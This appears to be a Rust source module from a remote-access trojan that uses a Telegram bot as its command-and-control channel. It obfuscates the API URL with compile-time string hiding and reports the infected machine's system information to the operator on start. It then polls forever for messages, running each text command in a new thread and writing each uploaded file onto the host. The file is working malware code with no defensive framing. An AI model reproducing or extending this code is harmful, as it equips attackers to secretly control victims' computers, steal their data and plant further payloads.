pub mod api;
pub mod handler;

pub use api::{send_message, send_file, escape_html};

use reqwest::blocking::Client;
use serde_json::Value;
use std::time::Duration;
use obfstr::obfstr;
use crate::sysinfo::get_system_info;
use crate::commands::sys;

pub fn poll_bot() {
    let client = Client::builder()
        .timeout(Duration::from_secs(15))
        .build()
        .unwrap();
    let base = obfstr!("https://api.telegram.org/bot").to_string();
    let token = crate::config::bot_token();
    let url = base + &token + obfstr!("/getUpdates");

    // skip old updates
    let mut last_update: i64 = 0;
    if let Ok(resp) = client.get(&url).query(&[
        ("offset", "-1".to_string()), ("timeout", "0".to_string()),
    ]).send() {
        if let Ok(json) = resp.json::<Value>() {
            if let Some(result) = json["result"].as_array() {
                if let Some(last) = result.last() {
                    last_update = last["update_id"].as_i64().unwrap_or(0) + 1;
                }
            }
        }
    }

    let _ = send_message(&client, &get_system_info());

    loop {
        let req = client.get(&url).query(&[
            ("offset", last_update.to_string()), ("timeout", "5".to_string()),
        ]);
        if let Ok(resp) = req.send() {
            if let Ok(json) = resp.json::<Value>() {
                if let Some(result) = json["result"].as_array() {
                    for update in result {
                        let update_id = update["update_id"].as_i64().unwrap_or(0);
                        if update_id >= last_update {
                            last_update = update_id + 1;
                            // FIX: spawn command in thread — non-blocking
                            if let Some(text) = update["message"]["text"].as_str() {
                                let cl = client.clone();
                                let msg = text.to_string();
                                std::thread::spawn(move || {
                                    handler::handle_command(&cl, &msg);
                                });
                            }
                            if let Some(doc) = update["message"].get("document") {
                                let file_id = doc["file_id"].as_str().unwrap_or("").to_string();
                                let file_name = doc["file_name"].as_str().unwrap_or("uploaded.bin").to_string();
                                if !file_id.is_empty() {
                                    let cl = client.clone();
                                    std::thread::spawn(move || {
                                        sys::upload(&cl, &file_id, &file_name);
                                    });
                                }
                            }
                        }
                    }
                }
            }
        }
        std::thread::sleep(Duration::from_secs(1));
    }
}
